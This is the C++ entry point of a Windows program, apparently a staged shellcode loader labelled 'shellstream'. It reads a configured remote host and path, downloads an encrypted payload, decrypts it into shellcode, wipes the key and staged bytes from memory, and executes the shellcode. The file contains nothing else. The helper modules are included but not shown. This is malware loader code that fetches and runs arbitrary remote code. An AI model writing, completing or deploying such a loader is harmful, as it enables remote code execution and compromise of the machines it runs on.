#include <windows.h>

#include <vector>

#include "config.h"
#include "crypto.h"
#include "execute.h"
#include "http.h"
#include "util.h"

int WINAPI WinMain(HINSTANCE instance, HINSTANCE previous_instance,
                   LPSTR command_line, int show_command) {
  (void)instance;
  (void)previous_instance;
  (void)command_line;
  (void)show_command;

  LoaderConfig config = load_config();
  if (config.host.empty() || config.path.empty()) {
    util::debug_log(L"[shellstream] incomplete configuration\n");
    return 1;
  }

  std::vector<uint8_t> staged;
  if (!http::fetch_payload(config, staged)) {
    util::debug_log(L"[shellstream] payload download failed\n");
    return 2;
  }

  std::vector<uint8_t> shellcode;
  if (!crypto::decrypt_payload(staged, config.encryption, config.key,
                               shellcode)) {
    util::debug_log(L"[shellstream] payload decryption failed\n");
    return 3;
  }

  util::secure_zero(staged.data(), staged.size());
  util::secure_zero(config.key.data(), config.key.size());

  const bool executed = execute::run_payload(config, shellcode);
  util::secure_zero(shellcode.data(), shellcode.size());
  return executed ? 0 : 4;
}
